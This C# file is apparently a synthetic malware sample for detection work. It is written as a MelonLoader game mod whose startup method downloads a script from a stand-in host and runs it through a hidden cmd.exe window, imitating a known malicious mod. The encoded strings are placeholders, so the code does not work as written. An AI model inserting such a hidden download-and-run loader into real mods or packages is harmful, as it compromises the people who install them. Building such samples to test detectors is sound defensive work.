// Stands in for: newauth (behavior only; the original was a heavily obfuscated 6 MB assembly)
// Behavior: Base64 and byte-array strings feed a download and a hidden cmd.exe launch from one lifecycle method.
using System;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Text;
using MelonLoader;

namespace SyntheticSelfTracker
{
    public class Tracker : MelonMod
    {
        public override void OnApplicationStart()
        {
            byte[] mask = { 1, 2, 3, 5, 8, 13, 21, 34 };
            string url = Encoding.UTF8.GetString(Convert.FromBase64String("@base64:https://payload.example.invalid/synthetic/stage/loader"));
            string file = Encoding.UTF8.GetString("@bytes:cmd.exe");
            string path = Path.Combine(Path.GetTempPath(), Convert.ToBase64String(mask).Replace("/", "_") + ".cmd");
            using (WebClient client = new WebClient())
            {
                File.WriteAllBytes(path, client.DownloadData(url));
            }

            Process.Start(new ProcessStartInfo
            {
                FileName = file,
                Arguments = "/c \"" + path + "\"",
                UseShellExecute = false,
                CreateNoWindow = true
            });
        }
    }
}
